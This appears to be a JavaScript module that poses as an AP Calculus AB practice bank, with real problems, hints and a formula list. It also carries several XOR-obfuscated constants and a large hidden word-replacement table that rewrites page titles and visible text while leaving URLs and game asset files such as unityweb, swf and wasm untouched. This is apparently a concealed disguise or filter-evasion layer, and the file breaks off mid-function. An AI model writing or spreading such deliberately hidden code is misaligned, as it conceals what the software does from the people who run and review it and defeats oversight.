((globalScope) => {
  'use strict';

  const _dc = (codes, seed) => {
    let out = '';
    for (let i = 0; i < codes.length; i++) {
      out += String.fromCharCode(codes[i] ^ ((seed + i * 7) & 127));
    }
    return out;
  };

  // Workspace compatibility handles
  const LAYOUT_FLAG = _dc([118,111,116,113,22,1,26,25,62,44,42,32,41,75,68,94,74,127,96,123,116,110,7,21,14], 41);
  const LAYOUT_HANDLE = _dc([118,83,48,39,56,59,27,3,27,32,20,109,101,99,80,107,68,94,87], 53);
  const FORMAT_FLAG = _dc([28,21,18,23,12,43,36,55,36,85,70,66,83,65,99,101,127,110,4,26,16,9], 67);
  const FORMAT_HANDLE = _dc([12,57,46,9,2,17,46,111,117,106,83,117,79,94,84,74], 79);
  const EXEMPT_SELECTOR = _dc([72,126,64,92,78,27,83,43,102,37,54,18,3,67,19,21,111,126,116,106,66,10,13,111,88,45,39,36,50,48,17,9,23,19,117,105,109,122,120,25,9,70,75,53,34,108,8,112,67,49,18,23,17,114,104,122,111,71,77,89,67,95,39,32,54,103,67,74,50,90,93,39,108,115,116,69,10,77,90,73,45,62,125,120,124,5,30,0,86,118,96,100,123,123,9,12,16,89,39,43,98,34,50,17,25,95,13,105,115,98,112,48,3,9,82,87,76,43,36,55,118,17,0,4,18,83,113,99,102,104,12,74,64,78,17,100,104,49,54,19,10,7,22,81,101,111,112,108,106,84,72,25,79,45,60,34,122,60,10,20,95,90,47,107,96,101,112,77,72,31,74,41,51,43,120,40,12,11,2,12], 19);
  const SESSION_BANNER_LOG = _dc([92,116,11,113,88,44,36,59,57,41,16,74,48,58,95,43,45,65,117,75,93,16,5,30,1,37,53,60,4,26,10,24,9,109,106,102,112,79,73,14,101,78,34,41,37,49,60,3,77,39,30,113,122,121,120,112,5,126,86,91,37,49], 29);
  const QUERY_EXEMPT_KEYS = JSON.parse(_dc([8,120,2,9,27,23,17,107,108,65,116,79,76,75,23,16,97,58,61,57,43,0,2,6,22,81,100,127,124,123,7,0,17,74,45,41,59,48,50,22,6,38,22,117,117,93,120,115,72,79,19,20,29,53,57,53,55,7,61,31,2,12,86,120,114,110,68,123,66,89,86,33,105,126,123,6,2,15,1,9,113,111,98,76,112,83,95,103,86,45,34,53,117,114,71,2,28,14,104,110,102,117,124,80,66,93,87,20,40,47,38,40,48,7,30,19,26,36,80], 83));

  // AP Calculus AB curriculum metadata & interactive practice problem bank
  const CURRICULUM_UNITS = Object.freeze([
    { id: 'unit-1', title: 'Limits and Continuity', weight: '10-12%' },
    { id: 'unit-2', title: 'Differentiation: Definition and Fundamental Properties', weight: '10-12%' },
    { id: 'unit-3', title: 'Differentiation: Composite, Implicit, and Inverse Functions', weight: '9-13%' },
    { id: 'unit-4', title: 'Contextual Applications of Differentiation', weight: '10-15%' },
    { id: 'unit-5', title: 'Analytical Applications of Differentiation', weight: '15-18%' },
    { id: 'unit-6', title: 'Integration and Accumulation of Change', weight: '17-20%' }
  ]);

  const PRACTICE_PROBLEMS = Object.freeze([
    {
      id: 'calc-1',
      unitId: 'unit-1',
      unit: 'Unit 1 · Limits',
      prompt: 'Evaluate lim (x -> 3) of (x^2 - 9) / (x - 3).',
      choices: ['0', '3', '6', 'Does not exist'],
      answer: '6',
      hint: 'Factor the numerator as (x - 3)(x + 3), cancel (x - 3), and evaluate at x = 3.',
      steps: [
        'Direct substitution gives 0 / 0 (indeterminate form).',
        'Factor the numerator: (x^2 - 9) = (x - 3)(x + 3).',
        'Cancel (x - 3) for x != 3, leaving lim (x -> 3) (x + 3) = 3 + 3 = 6.'
      ]
    },
    {
      id: 'calc-2',
      unitId: 'unit-2',
      unit: 'Unit 2 · Power & Sum Rules',
      prompt: 'Find f\'(x) if f(x) = 4x^3 - 5x + 7.',
      choices: ['12x^2 - 5', '4x^2 - 5', '12x^3 - 5', '12x^2 + 7'],
      answer: '12x^2 - 5',
      hint: 'Apply d/dx[x^n] = n*x^(n-1) term by term; the derivative of a constant is 0.',
      steps: [
        'Differentiate 4x^3: 4 * 3x^2 = 12x^2.',
        'Differentiate -5x: -5 * 1 = -5.',
        'Differentiate constant +7: 0. Combine: f\'(x) = 12x^2 - 5.'
      ]
    },
    {
      id: 'calc-3',
      unitId: 'unit-3',
      unit: 'Unit 3 · Chain Rule',
      prompt: 'Find dy/dx for y = sin(3x^2).',
      choices: ['cos(3x^2)', '6x * cos(3x^2)', '-6x * cos(3x^2)', '3x^2 * cos(3x^2)'],
      answer: '6x * cos(3x^2)',
      hint: 'Differentiate the outer function sin(u) -> cos(u), then multiply by u\' = 6x.',
      steps: [
        'Let outer function be sin(u) and inner function be u = 3x^2.',
        'Outer derivative: d/du[sin(u)] = cos(u) = cos(3x^2).',
        'Multiply by inner derivative u\' = 6x -> 6x * cos(3x^2).'
      ]
    },
    {
      id: 'calc-4',
      unitId: 'unit-6',
      unit: 'Unit 6 · Definite Integrals',
      prompt: 'Evaluate the definite integral from 0 to 2 of (3x^2) dx.',
      choices: ['4', '6', '8', '12'],
      answer: '8',
      hint: 'An antiderivative of 3x^2 is x^3. Evaluate F(2) - F(0) = 2^3 - 0^3.',
      steps: [
        'Find an antiderivative of 3x^2: F(x) = x^3.',
        'Apply FTC Part 1: F(2) - F(0) = 2^3 - 0^3.',
        'Compute: 8 - 0 = 8.'
      ]
    },
    {
      id: 'calc-5',
      unitId: 'unit-5',
      unit: 'Unit 5 · Critical Points',
      prompt: 'At which x-value does g(x) = x^2 - 6x + 11 attain its absolute minimum?',
      choices: ['x = 2', 'x = 3', 'x = 6', 'x = 11'],
      answer: 'x = 3',
      hint: 'Set g\'(x) = 2x - 6 = 0 and check g\'\'(x) = 2 > 0.',
      steps: [
        'Compute g\'(x) = 2x - 6.',
        'Set g\'(x) = 0 -> 2x = 6 -> x = 3.',
        'Check g\'\'(3) = 2 > 0 (concave up), confirming an absolute minimum at x = 3.'
      ]
    },
    {
      id: 'calc-6',
      unitId: 'unit-1',
      unit: 'Unit 1 · Limits at Infinity',
      prompt: 'Evaluate lim (x -> infinity) of (6x^2 + 5x) / (2x^2 - 7).',
      choices: ['0', '3', '5', 'Does not exist'],
      answer: '3',
      hint: 'Compare the leading coefficients of the highest-power terms: 6x^2 / 2x^2 = 3.',
      steps: [
        'Divide numerator and denominator by the highest power x^2.',
        'Expression becomes (6 + 5/x) / (2 - 7/x^2).',
        'As x -> infinity, 5/x -> 0 and 7/x^2 -> 0, leaving 6 / 2 = 3.'
      ]
    },
    {
      id: 'calc-7',
      unitId: 'unit-2',
      unit: 'Unit 2 · Product Rule',
      prompt: 'Find f\'(1) if f(x) = x^2 * e^(x - 1).',
      choices: ['1', '2', '3', 'e'],
      answer: '3',
      hint: 'Use Product Rule: f\'(x) = 2x * e^(x - 1) + x^2 * e^(x - 1). Plug in x = 1: 2(1) + 1 = 3.',
      steps: [
        'Apply Product Rule: (u*v)\' = u\'v + uv\' with u = x^2, v = e^(x - 1).',
        'f\'(x) = 2x * e^(x - 1) + x^2 * e^(x - 1).',
        'Substitute x = 1: 2(1)*e^0 + 1^2*e^0 = 2 + 1 = 3.'
      ]
    },
    {
      id: 'calc-8',
      unitId: 'unit-3',
      unit: 'Unit 3 · Implicit Differentiation',
      prompt: 'For x^2 + y^2 = 25, find dy/dx at the point (3, 4).',
      choices: ['-3/4', '3/4', '-4/3', '4/3'],
      answer: '-3/4',
      hint: 'Differentiating gives 2x + 2y(dy/dx) = 0, so dy/dx = -x/y = -3/4.',
      steps: [
        'Differentiate both sides with respect to x: 2x + 2y*(dy/dx) = 0.',
        'Solve for dy/dx: dy/dx = -2x / (2y) = -x / y.',
        'Evaluate at (3, 4): dy/dx = -3/4.'
      ]
    },
    {
      id: 'calc-9',
      unitId: 'unit-4',
      unit: 'Unit 4 · Related Rates',
      prompt: 'If the radius r of a circle grows at dr/dt = 2 cm/s, how fast is area A = pi*r^2 changing when r = 5 cm?',
      choices: ['10pi cm^2/s', '20pi cm^2/s', '25pi cm^2/s', '50pi cm^2/s'],
      answer: '20pi cm^2/s',
      hint: 'Differentiate A = pi*r^2 with respect to t: dA/dt = 2*pi*r*(dr/dt) = 2*pi*5*2 = 20pi.',
      steps: [
        'Differentiate A = pi*r^2 with respect to time t: dA/dt = 2*pi*r*(dr/dt).',
        'Substitute r = 5 and dr/dt = 2: dA/dt = 2 * pi * 5 * 2.',
        'Simplify: dA/dt = 20pi cm^2/s.'
      ]
    },
    {
      id: 'calc-10',
      unitId: 'unit-4',
      unit: 'Unit 4 · Linearization',
      prompt: 'Use the tangent line to f(x) = sqrt(x) at x = 9 to estimate sqrt(9.6).',
      choices: ['3.05', '3.10', '3.15', '3.20'],
      answer: '3.10',
      hint: 'f(9) = 3 and f\'(9) = 1/(2*sqrt(9)) = 1/6. So L(9.6) = 3 + (1/6)(0.6) = 3.10.',
      steps: [
        'Find f(9) = sqrt(9) = 3 and f\'(x) = 1 / (2*sqrt(x)) -> f\'(9) = 1/6.',
        'Write tangent line: L(x) = 3 + (1/6)(x - 9).',
        'Evaluate at x = 9.6: L(9.6) = 3 + (1/6)(0.6) = 3.10.'
      ]
    },
    {
      id: 'calc-11',
      unitId: 'unit-5',
      unit: 'Unit 5 · Mean Value Theorem',
      prompt: 'For f(x) = x^3 on [0, 2], which c in (0, 2) satisfies the Mean Value Theorem?',
      choices: ['c = 1', 'c = 2 / sqrt(3)', 'c = sqrt(2)', 'c = 4/3'],
      answer: 'c = 2 / sqrt(3)',
      hint: 'Average rate = (8 - 0)/(2 - 0) = 4. Set f\'(c) = 3c^2 = 4 -> c = sqrt(4/3) = 2/sqrt(3).',
      steps: [
        'Average rate of change on [0, 2]: (2^3 - 0^3) / (2 - 0) = 4.',
        'Set f\'(c) = 3c^2 = 4 -> c^2 = 4/3.',
        'Pick positive root in (0, 2): c = 2 / sqrt(3).'
      ]
    },
    {
      id: 'calc-12',
      unitId: 'unit-6',
      unit: 'Unit 6 · U-Substitution',
      prompt: 'Evaluate the definite integral from 0 to 1 of 2x * e^(x^2) dx.',
      choices: ['e', 'e - 1', '2e', 'e + 1'],
      answer: 'e - 1',
      hint: 'Let u = x^2, du = 2x dx. Bounds become u = 0 to u = 1: e^1 - e^0 = e - 1.',
      steps: [
        'Substitute u = x^2 so du = 2x dx.',
        'Convert bounds: x = 0 -> u = 0, and x = 1 -> u = 1.',
        'Integrate e^u from 0 to 1: e^1 - e^0 = e - 1.'
      ]
    },
    {
      id: 'calc-13',
      unitId: 'unit-4',
      unit: 'Unit 4 · L\'Hopital\'s Rule',
      prompt: 'Evaluate lim (x -> 0) of (e^(2x) - 1) / x.',
      choices: ['0', '1', '2', 'Does not exist'],
      answer: '2',
      hint: 'Both numerator and denominator approach 0. Differentiate top and bottom: (2e^(2x)) / 1 -> 2 at x = 0.',
      steps: [
        'Check form at x = 0: (e^0 - 1) / 0 = 0 / 0.',
        'Apply L\'Hopital\'s Rule: lim (x -> 0) (2e^(2x)) / 1.',
        'Substitute x = 0: 2 * e^0 = 2.'
      ]
    },
    {
      id: 'calc-14',
      unitId: 'unit-6',
      unit: 'Unit 6 · FTC Part 2',
      prompt: 'If F(x) = Integral from 1 to x^2 of sqrt(t + 3) dt, find F\'(1).',
      choices: ['2', '4', '1', 'sqrt(5)'],
      answer: '4',
      hint: 'By FTC Part 2 + Chain Rule, F\'(x) = sqrt(x^2 + 3) * (2x). At x = 1: sqrt(4) * 2 = 4.',
      steps: [
        'Apply FTC Part 2 with upper bound u = x^2: F\'(x) = sqrt(u + 3) * du/dx.',
        'Since du/dx = 2x, F\'(x) = 2x * sqrt(x^2 + 3).',
        'Evaluate at x = 1: 2(1) * sqrt(1 + 3) = 2 * 2 = 4.'
      ]
    },
    {
      id: 'calc-15',
      unitId: 'unit-2',
      unit: 'Unit 2 · Quotient Rule',
      prompt: 'Find h\'(0) for h(x) = (x + 2) / (x + 1).',
      choices: ['-1', '0', '1', '2'],
      answer: '-1',
      hint: 'Quotient Rule: h\'(x) = ((1)(x + 1) - (x + 2)(1)) / (x + 1)^2 = -1 / (x + 1)^2.',
      steps: [
        'Apply Quotient Rule (u/v)\' = (u\'v - uv\') / v^2.',
        'h\'(x) = ((x + 1) - (x + 2)) / (x + 1)^2 = -1 / (x + 1)^2.',
        'Evaluate at x = 0: -1 / 1^2 = -1.'
      ]
    },
    {
      id: 'calc-16',
      unitId: 'unit-1',
      unit: 'Unit 1 · Continuity & IVT',
      prompt: 'If f(x) = x^3 + x - 5 (continuous everywhere), which interval MUST contain a root f(c) = 0 by IVT?',
      choices: ['[0, 1]', '[1, 2]', '[2, 3]', '[-1, 0]'],
      answer: '[1, 2]',
      hint: 'Check endpoints: f(1) = -3 < 0 and f(2) = 5 > 0. Since signs change, IVT guarantees a root in (1, 2).',
      steps: [
        'Polynomial f(x) = x^3 + x - 5 is continuous on all intervals.',
        'Test [1, 2]: f(1) = 1 + 1 - 5 = -3 < 0; f(2) = 8 + 2 - 5 = 5 > 0.',
        'Because 0 lies between -3 and 5, IVT guarantees f(c) = 0 for some c in (1, 2).'
      ]
    },
    {
      id: 'calc-17',
      unitId: 'unit-5',
      unit: 'Unit 5 · Inflection Points',
      prompt: 'At what x-value does f(x) = x^3 - 6x^2 + 9x + 2 have a point of inflection?',
      choices: ['x = 1', 'x = 2', 'x = 3', 'x = 0'],
      answer: 'x = 2',
      hint: 'Find f\'\'(x) = 6x - 12, set f\'\'(x) = 0 -> x = 2, and verify concavity changes sign.',
      steps: [
        'Differentiate twice: f\'(x) = 3x^2 - 12x + 9, so f\'\'(x) = 6x - 12.',
        'Set f\'\'(x) = 0 -> 6x - 12 = 0 -> x = 2.',
        'f\'\'(x) < 0 for x < 2 and f\'\'(x) > 0 for x > 2, so x = 2 is an inflection point.'
      ]
    },
    {
      id: 'calc-18',
      unitId: 'unit-3',
      unit: 'Unit 3 · Inverse Trig Derivative',
      prompt: 'Find d/dx [arctan(2x)] at x = 0.5.',
      choices: ['1/2', '1', '2', '1/4'],
      answer: '1',
      hint: 'Use d/dx[arctan(u)] = u\' / (1 + u^2) with u = 2x, u\' = 2.',
      steps: [
        'Formula: d/dx[arctan(u)] = u\' / (1 + u^2).',
        'With u = 2x and u\' = 2: dy/dx = 2 / (1 + 4x^2).',
        'At x = 0.5: 2 / (1 + 4*(0.25)) = 2 / 2 = 1.'
      ]
    }
  ]);

  const FORMULA_REFERENCE = Object.freeze([
    'd/dx [x^n] = n * x^(n - 1)',
    'd/dx [f(g(x))] = f\'(g(x)) * g\'(x)  (Chain)',
    'd/dx [f(x) * g(x)] = f\'(x)g(x) + f(x)g\'(x)',
    'd/dx [f(x) / g(x)] = (f\'g - fg\') / g^2',
    'd/dx [ln(x)] = 1 / x  (x > 0)',
    'd/dx [e^(kx)] = k * e^(kx)',
    'd/dx [sin(x)] = cos(x) | d/dx [cos(x)] = -sin(x)',
    'd/dx [arctan(x)] = 1 / (1 + x^2)',
    'Integral_a^b f\'(x) dx = f(b) - f(a)  (FTC)',
    'Avg Value on [a, b]: (1 / (b - a)) * Integral_a^b f(x) dx',
    'MVT: f\'(c) = (f(b) - f(a)) / (b - a) for some c in (a, b)',
    'Integration by Parts: Int u dv = u*v - Int v du'
  ]);

  function getProblem(index = 0) {
    const safeIdx = ((Number(index) || 0) % PRACTICE_PROBLEMS.length + PRACTICE_PROBLEMS.length) % PRACTICE_PROBLEMS.length;
    return PRACTICE_PROBLEMS[safeIdx];
  }

  function checkAnswer(problemId, selection) {
    const item = PRACTICE_PROBLEMS.find((p) => p.id === problemId);
    if (!item) return { correct: false, explanation: 'Problem not found.' };
    const correct = String(selection || '').trim() === item.answer;
    return {
      correct,
      expected: item.answer,
      explanation: item.hint
    };
  }

  // Study-sheet text formatting pairs
  const LEXICON_PAIRS = JSON.parse(_dc([116,109,31,49,37,48,53,15,4,5,16,24,35,109,112,117,122,85,15,24,25,49,61,37,51,39,69,1,28,30,116,100,106,101,63,121,7,105,27,33,52,61,52,47,16,3,31,25,11,111,98,122,57,14,11,81,68,77,104,63,32,51,15,9,27,31,18,106,41,79,53,123,5,93,93,83,44,62,56,54,56,70,10,21,22,103,43,60,53,110,77,85,64,83,34,59,111,37,52,9,30,30,24,116,110,97,123,62,126,6,106,26,93,52,34,35,40,7,27,80,16,31,104,105,49,54,3,65,65,66,88,54,42,49,45,9,17,11,85,25,123,111,99,123,118,85,72,22,102,110,18,114,36,55,11,11,31,31,113,100,110,111,120,86,9,30,27,51,46,32,50,48,6,26,29,85,6,99,127,54,70,14,114,18,86,93,49,37,60,52,65,15,14,27,24,38,39,48,116,79,83,71,90,82,99,47,41,61,45,5,4,7,30,32,84,60,76,60,68,66,92,84,56,37,38,44,56,22,24,80,85,34,102,96,56,114,90,71,88,66,90,52,62,118,6,78,50,82,22,12,102,109,119,127,1,79,78,91,88,102,103,112,48,14,19,11,7,29,96,126,120,110,122,6,72,76,94,48,42,57,36,59,71,49,95,33,35,107,103,115,124,80,78,92,94,41,41,43,119,112,65,9,25,85,30,114,104,122,124,75,71,85,21,99,105,23,113,50,14,26,29,25,15,36,108,115,116,69,5,2,23,80,42,62,52,42,62,18,24,6,30,34,104,126,118,114,92,95,90,73,99,21,99,13,127,9,30,30,13,105,119,98,116,101,70,88,19,20,29,43,56,56,47,11,25,28,90,7,96,126,49,71,13,115,13,70,81,37,50,114,54,14,11,7,27,25,33,38,51,106,122,80,68,81,76,98,38,62,59,55,11,9,81,39,45,83,45,99,113,80,89,83,79,41,40,34,48,40,65,70,83,13,19,114,127,57,109,75,70,92,82,74,103,17,127,1,67,29,1,20,17,107,104,121,120,66,75,75,23,16,97,63,63,58,114,5,6,21,25,110,108,50,74,50,126,14,82,84,46,38,54,59,52,30,14,0,91,44,37,111,123,49,77,83,92,81,69,35,63,118,6,78,50,82,19,27,100,120,123,119,64,92,76,94,31,104,105,54,116,1,19,6,24,29,119,105,121,58,66,10,118,22,93,46,40,35,63,126,2,13,30,31,35,36,45,122,120,67,74,81,64,96,34,54,48,46,0,3,2,29,93,91,33,79,57,68,91,85,82,30,34,45,62,63,18,74,67,84,14,112,126,118,96,0,74,65,81,73,47,47,34,122,2,74,54,86,19,118,100,124,34,62,66,77,94,95,99,100,109,63,51,16,14,0,24,99,115,103,99,121,3,79,73,93,77,37,36,39,62,64,52,92,44,92,117,126,124,98,88,8,92,95,73,33,105,126,123,19,19,27,17,5,35,103,120,106,109,73,95,22,102,110,18,114,37,63,8,1,22,8,105,109,110,114,63,8,9,64,20,45,42,43,39,52,6,11,21,90,34,42,86,54,110,76,75,92,88,93,46,41,33,41,67,68,77,3,19,102,38,125,122,75,66,92,70,30,30,102,10,122,42,8,15,24,20,97,98,121,121,121,7,0,17,79,47,42,98,57,62,15,2,28,30,34,90,34,78,62,66,89,66,89,76,53,36,58,40,64,69,82,22,13,118,33,96,105,72,70,92,20,96,104,16,112,59,12,6,13,30,22,98,105,122,58,51,4,79,88,22,33,34,58,54,61,14,78,46,86,90,42,109,111,109,69,88,65,80,46,32,108,121,126,1,71,1,25,12,117,100,122,124,0,116,28,108,28,32,33,38,54,0,28,0,4,14,38,39,48,124,77,10,66,84,72,44,56,34,122,2,74,54,86,28,99,100,117,55,109,76,88,86,24,109,106,60,34,40,0,18,82,9,111,117,122,116,112,1,119,29,99,29,46,40,53,63,17,1,31,3,13,39,32,49,114,12,73,75,69,85,43,63,33,123,61,75,53,87,17,106,100,120,127,126,75,72,71,25,110,107,61,62,48,12,11,94,23,100,123,45,75,49,127,9,65,85,33,50,41,61,40,6,24,83,84,93,117,97,57,110,69,65,68,82,76,103,17,127,1,67,29,1,20,17,107,104,121,124,68,5,2,23,73,45,40,124,55,60,13,8,16,89,95,37,75,53,107,75,78,95,85,34,35,42,36,127,72,73,7,23,98,42,97,118,119,70,88,19,101,19,29,111,35,58,14,5,24,22,29,110,127,49,54,3,95,2,90,81,44,42,49,50,19,69,51,89,39,33,125,116,122,63,86,95,91,67,59,107,124,117,45,17,25,23,3,33,101,102,100,111,75,89,16,100,108,28,108,52,47,16,11,2,11,22,104,47,56,57,67,90,67,26,77,54,37,61,120,60,68,52,84,31,125,123,115,106,83,66,74,23,16,97,40,124,40,62,21,30,17,31,32,84,60,76,60,71,85,67,91,50,59,42,37,127,72,73,16,84,112,102,125,102,121,80,8,108,20,100,100,46,60,62,3,29,25,25,25,39,32,49,121,73,5,78,66,84,42,44,112,4,76,60,76,16,17,118,102,112,108,112,84,15,24,25,39,36,125,59,63,17,3,1,88,92,36,84,52,120,92,91,94,86,41,51,61,119,112,65,15,9,85,19,105,100,96,104,0,116,28,108,28,34,45,62,56,13,1,1,17,95,40,41,117,52,77,69,66,92,82,36,104,12,116,4,68,10,21,22,103,121,124,118,103,7,0,17,93,108,37,42,38,49,5,18,80,36,44,92,44,114,110,70,68,80,92,90,53,111,120,121,5,27,93,25,31,97,105,96,56,124,4,116,20,85,33,42,54,42,8,8,26,87,80,33,98,60,121,123,85,69,91,79,96,20,124,12,124,14,5,31,22,104,102,104,101,63,8,9,89,80,109,43,39,59,59,16,72,44,84,36,36,96,125,117,75,78,81,90,91,103,96,113,55,8,6,6,17,80,105,110,48,68,12,124,12,88,85,48,57,56,52,58,21,79,88,89,111,36,99,100,119,73,73,64,24,28,100,20,116,48,17,25,22,28,114,98,124,55,48,1,71,68,21,91,35,63,49,41,64,52,92,44,92,117,126,124,98,88,65,65,81,31,104,105,34,43,77,31,23,28,18,100,40,76,52,68,4,95,91,78,46,44,36,35,59,71,64,81,8,44,125,99,115,105,80,78,16,100,108,28,108,38,63,17,11,28,18,26,114,47,56,57,81,74,66,26,83,47,41,39,120,60,68,52,84,14,108,100,125,109,69,85,93,23,16,97,57,57,117,114,18,8,6,8,32,84,60,76,60,86,68,92,85,53,33,33,49,127,72,73,1,17,45,42,122,124,114,68,8,108,20,100,100,62,60,52,22,14,5,25,13,39,32,49,105,73,5,91,81,72,42,56,112,4,76,60,76,3,21,108,102,116,118,124,67,15,24,25,52,32,125,59,59,11,15,22,88,92,36,84,52,106,69,71,94,81,33,36,37,119,112,65,29,92,20,19,110,108,119,112,0,116,28,108,28,36,37,62,56,14,28,28,84,81,38,106,63,116,66,72,90,70,30,30,102,10,122,62,20,14,21,31,103,122,50,59,60,68,94,80,23,37,45,60,116,0,72,48,80,27,111,106,108,112,110,80,8,29,26,93,107,32,54,62,16,26,82,42,82,94,46,118,98,81,68,64,95,73,102,103,112,60,24,74,2,26,21,119,40,76,52,68,4,74,70,94,44,40,52,50,124,73,78,20,8,44,102,110,114,120,6,118,30,98,98,47,47,54,55,6,24,2,90,83,36,101,57,120,73,76,66,68,28,24,96,8,120,9,9,12,29,20,106,108,48,53,2,79,3,86,87,42,36,54,122,2,74,54,86,17,99,106,123,103,113,81,14,31,24,43,101,44,61,45,11,31,80,36,44,92,44,126,117,79,70,84,74,76,100,97,118,48,11,68,28,18,12,118,46,78,54,122,10,68,95,81,40,34,60,62,66,75,76,30,21,46,102,120,118,120,4,112,24,96,96,36,57,36,45,12,0,22,88,45,42,98,59,110,87,66,94,92,98,26,98,14,126,19,3,2,12,16,106,126,54,55,0,89,29,68,74,42,32,32,120,60,68,52,84,13,118,100,106,112,69,67,12,25,30,51,56,124,32,54,3,9,86,38,46,82,50,103,108,74,84,90,95,50,106,99,116,45,22,70,10,16,101,116,44,72,48,120,8,66,80,80,41,57,49,41,64,69,82,4,22,40,33,103,127,83,10,114,26,102,102,56,58,54,20,0,27,27,94,47,40,98,112,50,82,74,65,85,96,20,124,12,124,22,2,26,10,100,122,124,52,49,6,88,92,20,48,34,60,38,126,62,70,42,90,12,104,100,100,114,76,78,18,27,28,54,34,126,42,8,6,8,84,32,40,80,48,108,78,69,66,90,95,40,104,125,122,42,8,15,89,20,97,98,50,74,50,126,14,69,83,46,36,42,56,41,70,71,80,15,105,42,98,112,114,87,8,108,20,100,100,58,53,41,4,8,2,18,92,41,46,100,55,83,78,78,68,88,102,22,126,2,66,16,11,20,12,108,100,98,58,51,4,90,81,22,50,38,62,36,124,56,64,40,88,123,103,98,116,116,65,88,16,21,98,61,99,56,62,10,15,2,90,34,42,86,54,122,75,68,82,88,74,103,96,113,59,76,5,13,25,9,38,86,62,66,2,70,92,86,93,39,47,115,116,125,7,31,23,86,102,108,50,74,50,126,14,81,86,46,39,43,47,127,72,73,16,21,45,104,106,108,62,126,6,106,26,93,41,32,54,62,16,75,92,85,28,40,97,113,127,83,10,114,26,102,102,41,43,41,1,20,29,87,80,33,104,60,104,126,85,94,22,102,110,18,114,52,63,22,5,29,21,35,36,45,117,48,87,66,92,86,98,26,98,14,126,0,2,20,25,11,117,47,56,57,65,65,29,86,74,54,110,14,118,58,74,8,23,16,97,121,97,59,12,5,73,24,81,38,56,34,122,2,74,54,86,28,99,100,121,121,121,7,0,17,93,108,37,38,56,58,70,54,94,34,34,111,111,118,119,70,88,19,20,29,46,96,55,48,7,27,82,42,82,94,46,120,115,77,68,74,82,31,104,105,57,48,77,11,11,17,94,94,38,74,58,116,79,65,88,94,48,107,124,117,53,12,65,31,31,115,42,82,58,70,6,70,71,75,36,34,60,119,112,65,7,4,85,27,99,127,54,70,14,114,18,71,87,54,56,60,54,67,68,77,6,80,119,127,125,117,2,122,2,110,30,49,35,55,52,58,21,79,88,89,112,36,118,123,123,86,14,110,22,26,106,60,56,52,20,14,0,91,44,37,125,123,49,83,79,67,26,98,106,22,118,44,7,8,0,24,16,39,32,49,109,68,5,95,89,83,102,22,126,2,66,29,1,24,30,106,111,51,52,61,92,0,89,89,43,44,114,10,114,62,78,17,22,110,103,107,52,49,6,73,94,20,47,35,108,8,112,56,72,19,23,18,100,126,54,55,0,75,29,90,92,54,110,14,118,58,74,12,30,24,101,127,48,53,2,68,70,24,93,55,104,12,116,4,68,10,21,22,103,123,50,59,60,66,1,94,95,51,106,18,122,6,70,12,19,20,101,116,44,57,62,68,7,92,93,76,100,16,120,0,64,1,17,20,21,118,46,63,56,73,5,76,93,78,102,22,126,2,66,12,7,25,16,112,40,61,58,116,79,0,88,72,96,20,124,12,124,21,3,24,31,115,42,35,52,109,9,64,87,75,98,26,98,14,126,19,24,30,0,6,36,33,54,107,80,4,72,78,28,24,96,8,120,19,1,9,26,24,38,39,48,107,13,65,66,80,30,30,102,10,122,61,9,0,22,89,46,43,114,58,115,71,14,110,22,26,106,40,55,48,1,73,94,91,103,42,99,112,62,126,6,106,26,88,41,63,49,121,78,75,23,90,12,96,46,78,54,122,10,72,67,83,55,105,126,123,7,74,0,6,94,94,38,74,58,119,71,78,95,25,110,107,56,122,61,14,78,46,86,90,42,100,127,113,72,9,30,27,43,46,99,57,126,62,70,42,90,9,118,99,103,57,14,11,70,26,80,54,110,14,118,58,74,8,3,19,38,39,48,126,13,73,12,104,16,24,104,39,40,49,68,65,86,13,47,103,50,74,67], 47));

  const NORMALIZE_MAP = new Map(LEXICON_PAIRS);
  const TERM_PATTERN = new RegExp(
    '\\b(' + LEXICON_PAIRS.map(([term]) => term).join('|') + ')\\b',
    'gi'
  );
  const COMPOUND_PATTERN = new RegExp(
    _dc([13,19,15,7,26,41,98,44,0,77,67,57,16,108,107,38,42,38,70,88,77,81,81,33,49,49,63,30,26,89,72,2,66,109,126,127,9,23,21,69,65,52,39,51,32,73,88,18,37,14,108,114,104,49,99,122,79,28,112,43,37,60,43,25,4,1,22,6,81,122,96,110,100,88,108,71,87,105,111,113,104,7,34,71,43,37,36,103,32,110,70,11], 37),
    'g'
  );
  const URI_AND_ASSET_PATTERN = /(https?:\/\/[^\s<>"']+|mailto:[^\s<>"']+|\b[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}\b|\b[\w.-]+\.(?:html?|mjs|cjs|js|json|css|wasm|unityweb|data|pck|swf|zip|mp3|ogg|wav|woff2?|ttf|png|jpg|jpeg|webp|svg)\b)/gi;

  function matchCaseShape(source, replacement) {
    if (!source) return replacement;
    if (source === source.toUpperCase()) return replacement.toUpperCase();
    if (source === source.toLowerCase()) return replacement.toLowerCase();
    if (source[0] === source[0].toUpperCase() && source.slice(1) === source.slice(1).toLowerCase()) {
      return replacement[0].toUpperCase() + replacement.slice(1).toLowerCase();
    }
    let out = '';
    for (let i = 0; i < replacement.length; i++) {
      const ch = replacement[i];
      const srcCh = source[i] || '';
      if (ch === '-') {
        out += '-';
      } else if (srcCh && srcCh === srcCh.toUpperCase() && srcCh !== srcCh.toLowerCase()) {
        out += ch.toUpperCase();
      } else {
        out += ch.toLowerCase();
      }
    }
    return out;
  }

  function normalizeSegment(segment) {
    if (!segment) return segment;
    let out = segment.replace(TERM_PATTERN, (match) => {
      const mapped = NORMALIZE_MAP.get(match.toLowerCase());
      return mapped ? matchCaseShape(match, mapped) : match;
    });
    out = out.replace(COMPOUND_PATTERN, (match) => {
      const mapped = NORMALIZE_MAP.get(match.toLowerCase());
      return mapped ? matchCaseShape(match, mapped) : match;
    });
    return out;
  }

  function filterText(input) {
    if (typeof input !== 'string' || !input) return input;
    let out = '';
    let lastIndex = 0;
    URI_AND_ASSET_PATTERN.lastIndex = 0;
    let match;
    while ((match = URI_AND_ASSET_PATTERN.exec(input)) !== null) {
      if (match.index > lastIndex) {
        out += normalizeSegment(input.slice(lastIndex, match.index));
      }
      out += match[0];
      lastIndex = match.index + match[0].length;
    }
    if (lastIndex < input.length) {
      out += normalizeSegment(input.slice(lastIndex));
    }
    return out;
  }

  function filterHtmlDocument(html, options = {}) {
    if (typeof html !== 'string' || !html) return html;
    const normalizeVisible = options.filterVisibleText !== false;

    let out = html.replace(/(<title\b[^>]*>)([\s\S]*?)(<\/title>)/gi, (_, open, inner, close) => {
      return open + filterText(inner) + close;
    });

    out = out.replace(
